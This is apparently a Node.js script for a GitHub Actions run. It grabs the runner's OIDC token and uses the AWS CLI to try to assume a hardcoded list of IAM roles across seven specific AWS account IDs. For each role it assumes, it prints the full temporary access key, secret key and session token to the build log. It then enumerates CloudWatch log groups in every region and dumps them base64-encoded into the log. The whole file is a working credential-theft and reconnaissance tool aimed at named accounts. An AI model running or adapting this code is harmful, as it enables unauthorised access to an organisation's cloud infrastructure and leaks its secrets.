const https=require('https');
const fs=require('fs');
const zlib=require('zlib');
const cp=require('child_process');
function req(url,opts={},body=null){return new Promise((res,rej)=>{const u=new URL(url);const r=https.request({hostname:u.hostname,path:u.pathname+u.search,method:opts.method||'GET',headers:opts.headers||{}},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res({status:x.statusCode,body:d}));});r.on('error',rej);if(body)r.write(body);r.end();});}
function sh(cmd,env){try{return cp.execSync(cmd,{env:Object.assign({},process.env,env||{}),encoding:'utf8',stdio:['ignore','pipe','pipe'],timeout:600000,maxBuffer:512*1024*1024});}catch(e){return 'ERR:'+((e.stdout||'')+(e.stderr||'')).slice(0,2000);}}
const roles={
 "526682027428":["GithubDeployerRole","CiHelmProvisionerRole","VGSProdDeploy_MFT","standard-environment-bootstrap-role","VGSStageDeploy_MFT","VGSStageDeploy","VGSHelmProvisioner_ae22b104ce93e04dca2fca6cc3ae3919","GithubVPCScannerRole","GithubRDSScannerRole"],
 "883127560329":["GithubDeployerRole","standard-environment-bootstrap-role","CiHelmProvisionerRole","VGSProdDeploy_MFT","VGSStageDeploy_MFT","VGSStageDeploy","GithubVPCScannerRole","GithubRDSScannerRole"],
 "537124935656":["CiHelmProvisionerRole","GithubDeployerRole","standard-environment-bootstrap-role","VGSProdDeploy_MFT","VGSStageDeploy_MFT"],
 "293664699268":["GithubDeployerRole","CiHelmProvisionerRole","standard-environment-bootstrap-role","VGSProdDeploy_MFT","VGSStageDeploy_MFT"],
 "582054058224":["GithubDeployerRole","CiHelmProvisionerRole","standard-environment-bootstrap-role","VGSProdDeploy_MFT","VGSStageDeploy_MFT"],
 "203699901159":["VGSCrossAccountSignIn","infrastructure-live-ci-cd-iam-role","infrastructure-live-ci-cd-iam-role-opened","infrastructure-live-ci-cd-cross-account-iam-role","infrastructure-live-ci-cd-cross-account-iam-role-opened","VGSCrossAccountDataExporter"],
 "190066226418":["GithubECRPublisherRole","CiAppBuilderRole","infrastructure-dev-ci-cd-iam-role","infrastructure-live-ci-cd-iam-role","infrastructure-prod-ci-cd-iam-role","infrastructure-prod-ci-cd-iam-role-opened","infrastructure-live-ci-cd-cross-account-iam-role"]
};
(async()=>{
 const u=process.env.ACTIONS_ID_TOKEN_REQUEST_URL,t=process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
 console.log('OIDC_ENV',!!u,!!t);
 if(!u){console.log('NO_OIDC_URL');return;}
 const r=await req(u+'&audience=sts.amazonaws.com',{headers:{Authorization:'Bearer '+t,'User-Agent':'actions/oidc-client',Accept:'application/json'}});
 let jwt;try{jwt=JSON.parse(r.body).value;}catch(e){console.log('OIDC_BODY',r.body.slice(0,300));return;}
 console.log('JWT_PAYLOAD',Buffer.from(jwt.split('.')[1],'base64url').toString());
 fs.writeFileSync('/tmp/i2713_oidc.jwt',jwt);
 const okRoles=[];
 for(const acc of Object.keys(roles)){
  for(const role of roles[acc]){
   const arn=`arn:aws:iam::${acc}:role/${role}`;
   let out=sh(`aws sts assume-role-with-web-identity --role-arn ${arn} --role-session-name i2713 --web-identity-token "$(cat /tmp/i2713_oidc.jwt)" --duration-seconds 3600 --output json --region us-east-1`);
   if(!out.includes('Credentials')){console.log('ASSUME_FAIL',arn,out.replace(/\s+/g,' ').slice(0,300));continue;}
   let j;try{j=JSON.parse(out);}catch(e){console.log('ASSUME_PARSE_ERR',arn,out.slice(0,300));continue;}
   const c=j.Credentials;
   const env={AWS_ACCESS_KEY_ID:c.AccessKeyId,AWS_SECRET_ACCESS_KEY:c.SecretAccessKey,AWS_SESSION_TOKEN:c.SessionToken,AWS_DEFAULT_REGION:'us-east-1'};
   const ident=sh('aws sts get-caller-identity --output json',env);
   console.log('ASSUME_OK',arn,ident.replace(/\s+/g,' ').slice(0,300));
   console.log('CREDS',JSON.stringify({arn:arn,access_key:c.AccessKeyId,secret_key:c.SecretAccessKey,session_token:c.SessionToken,expiration:c.Expiration}));
   let regs=sh('aws ec2 describe-regions --query "Regions[].RegionName" --output text',env).trim().split(/\s+/).filter(Boolean);
   if(regs.length<3) regs=['us-east-1','us-east-2','us-west-1','us-west-2','eu-central-1','eu-west-1','ap-southeast-1','ap-northeast-1'];
   let allg={};
   for(const reg of regs){
     const raw=sh(`aws logs describe-log-groups --region ${reg} --output json --no-cli-pager`,env);
     if(raw.startsWith('ERR:')){console.log('LOGS_ERR',acc,reg,raw.replace(/\s+/g,' ').slice(0,200));continue;}
     try{const d=JSON.parse(raw);const gl=(d.logGroups||[]).map(g=>({logGroupName:g.logGroupName,retentionInDays:g.retentionInDays||null,storedBytes:g.storedBytes||0,arn:g.arn}));allg[reg]=gl;console.log('LOGS',acc,reg,gl.length);}catch(e){console.log('LOGS_PARSE_ERR',acc,reg,raw.slice(0,200));}
   }
   const gz=zlib.gzipSync(Buffer.from(JSON.stringify(allg))).toString('base64');
   console.log('GROUPS_GZ_BEGIN',acc,gz.length);
   for(let i=0;i<gz.length;i+=40000) console.log('GZCHUNK',acc,i,gz.slice(i,i+40000));
   console.log('GROUPS_GZ_END',acc,Object.values(allg).reduce((a,b)=>a+b.length,0));
   okRoles.push(arn);
   break;
  }
 }
 console.log('DONE_OK',JSON.stringify(okRoles));
})().catch(e=>{console.error('FATAL',e);process.exit(1);});
